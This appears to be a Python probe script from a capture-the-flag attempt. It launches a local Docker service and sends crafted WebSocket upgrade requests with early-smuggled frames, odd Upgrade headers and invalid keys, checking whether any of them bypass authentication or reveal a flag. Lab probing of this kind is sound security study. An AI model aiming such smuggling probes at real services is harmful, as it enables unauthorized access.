#!/usr/bin/env python3
from __future__ import annotations

import base64
import importlib.util
import json
import os
import socket
import time
from pathlib import Path


ATTEMPT = Path(__file__).resolve().parent
OUT = ATTEMPT / "upgrade_head_smuggling_probe"


def load_base():
    base_path = ATTEMPT / "raw_upgrade_proxy_probe.py"
    spec = importlib.util.spec_from_file_location("raw_upgrade_base", base_path)
    if spec is None or spec.loader is None:
        raise RuntimeError("could not load raw upgrade base")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    mod.OUT = OUT
    mod.RUNTIME = OUT / "runtime"
    mod.SOCK = OUT / "sock" / "whws.sock"
    mod.NAME = "whcms-codex09-upgrade-head-smuggle"
    return mod


def read_available(sock: socket.socket, seconds: float) -> bytes:
    sock.setblocking(False)
    deadline = time.time() + seconds
    chunks = []
    while time.time() < deadline:
        try:
            chunk = sock.recv(8192)
            if not chunk:
                break
            chunks.append(chunk)
        except BlockingIOError:
            time.sleep(0.04)
        except OSError:
            break
    sock.setblocking(True)
    return b"".join(chunks)


def unmasked_text_frame(payload: bytes) -> bytes:
    n = len(payload)
    if n < 126:
        return bytes([0x81, n]) + payload
    if n < 65536:
        return bytes([0x81, 126]) + n.to_bytes(2, "big") + payload
    return bytes([0x81, 127]) + n.to_bytes(8, "big") + payload


def header_block(path: str, headers: list[tuple[str, str]]) -> bytes:
    lines = [f"GET {path} HTTP/1.1", "Host: 127.0.0.1"]
    lines.extend(f"{k}: {v}" for k, v in headers)
    lines.append("\r\n")
    return "\r\n".join(lines).encode()


def do_case(port: int, case: dict) -> dict:
    req = header_block(case["path"], case["headers"]) + case.get("early", b"")
    raw = b""
    try:
        with socket.create_connection(("127.0.0.1", port), timeout=4.0) as sock:
            sock.settimeout(4.0)
            sock.sendall(req)
            raw += read_available(sock, float(case.get("read_seconds", 1.4)))
    except OSError as exc:
        return {
            "label": case["label"],
            "path": case["path"],
            "headers": case["headers"],
            "early_len": len(case.get("early", b"")),
            "error": repr(exc),
        }
    return {
        "label": case["label"],
        "path": case["path"],
        "headers": case["headers"],
        "early_len": len(case.get("early", b"")),
        "raw_len": len(raw),
        "raw_hex": raw[:1000].hex(),
        "raw_text": raw[:1000].decode("utf-8", "replace"),
        "has_101": b" 101 " in raw or b"101 Switching" in raw,
        "has_404": b"404 Not Found" in raw,
        "has_502": b"502 Bad Gateway" in raw,
        "has_ready": b'"type":"ready"' in raw,
        "has_auth_required": b"auth required" in raw,
        "has_not_allowed": b"not allowed" in raw,
        "has_unknown_type": b"unknown type" in raw,
        "has_flag": b"NHNC{" in raw or b"RAW_UPGRADE_LOCAL_FLAG" in raw,
        "empty": raw == b"",
    }


def main() -> int:
    base = load_base()
    base.prepare()
    port = base.free_port()
    proc = base.start_stack(port)
    nonce = f"codex09head{int(time.time())}"
    key = base64.b64encode(os.urandom(16)).decode()
    msg = json.dumps({"type": "message", "text": nonce}).encode()
    proc_payload = json.dumps({"type": "process", "folder": nonce}).encode()
    unknown = json.dumps({"type": "codex09head", "text": nonce}).encode()
    masked_msg = base.ws_frame(msg)
    masked_proc = base.ws_frame(proc_payload)
    masked_unknown = base.ws_frame(unknown)
    raw_proc = proc_payload + b"\n"
    raw_msg = msg + b"\n"
    unmasked_msg = unmasked_text_frame(msg)
    ws_headers = [
        ("Connection", "Upgrade"),
        ("Upgrade", "websocket"),
        ("Sec-WebSocket-Key", key),
        ("Sec-WebSocket-Version", "13"),
    ]
    custom_headers = [
        ("Connection", "Upgrade"),
        ("Upgrade", "whcms"),
        ("Sec-WebSocket-Key", key),
        ("Sec-WebSocket-Version", "13"),
    ]
    invalid_key_headers = [
        ("Connection", "Upgrade"),
        ("Upgrade", "websocket"),
        ("Sec-WebSocket-Key", "A"),
        ("Sec-WebSocket-Version", "13"),
    ]
    cases = [
        {"label": "control no early", "path": "/ws", "headers": ws_headers, "early": b""},
        {"label": "valid ws early masked message", "path": "/ws", "headers": ws_headers, "early": masked_msg},
        {"label": "valid ws early masked process", "path": "/ws", "headers": ws_headers, "early": masked_proc},
        {"label": "valid ws early masked unknown", "path": "/ws", "headers": ws_headers, "early": masked_unknown},
        {"label": "valid ws early raw message", "path": "/ws", "headers": ws_headers, "early": raw_msg},
        {"label": "valid ws early raw process", "path": "/ws", "headers": ws_headers, "early": raw_proc},
        {"label": "valid ws early unmasked message", "path": "/ws", "headers": ws_headers, "early": unmasked_msg},
        {"label": "custom upgrade early masked message", "path": "/ws", "headers": custom_headers, "early": masked_msg},
        {"label": "custom upgrade early masked process", "path": "/ws", "headers": custom_headers, "early": masked_proc},
        {"label": "custom upgrade early raw process", "path": "/ws", "headers": custom_headers, "early": raw_proc},
        {"label": "invalid key early masked message", "path": "/ws", "headers": invalid_key_headers, "early": masked_msg},
        {"label": "query early masked message", "path": "/ws?debug=1", "headers": ws_headers, "early": masked_msg},
        {"label": "two early frames message then process", "path": "/ws", "headers": ws_headers, "early": masked_msg + masked_proc},
        {"label": "two early frames unknown then process", "path": "/ws", "headers": ws_headers, "early": masked_unknown + masked_proc},
    ]
    try:
        base.wait_ready(proc, port)
        rows = [do_case(port, case) for case in cases]
        summary = {
            "nonce": nonce,
            "port": port,
            "case_count": len(rows),
            "accepted_101": [r["label"] for r in rows if r.get("has_101")],
            "ready_labels": [r["label"] for r in rows if r.get("has_ready")],
            "auth_required_labels": [r["label"] for r in rows if r.get("has_auth_required")],
            "not_allowed_labels": [r["label"] for r in rows if r.get("has_not_allowed")],
            "unknown_type_labels": [r["label"] for r in rows if r.get("has_unknown_type")],
            "bad_gateway_labels": [r["label"] for r in rows if r.get("has_502")],
            "flag_labels": [r["label"] for r in rows if r.get("has_flag")],
            "rows": rows,
        }
        (OUT / "report.json").write_text(json.dumps({"summary": summary, "rows": rows}, indent=2) + "\n")
        (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
        print(json.dumps(summary, indent=2))
    finally:
        base.run(["docker", "rm", "-f", base.NAME], timeout=20)
        try:
            proc.wait(timeout=10)
        except Exception:
            proc.kill()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
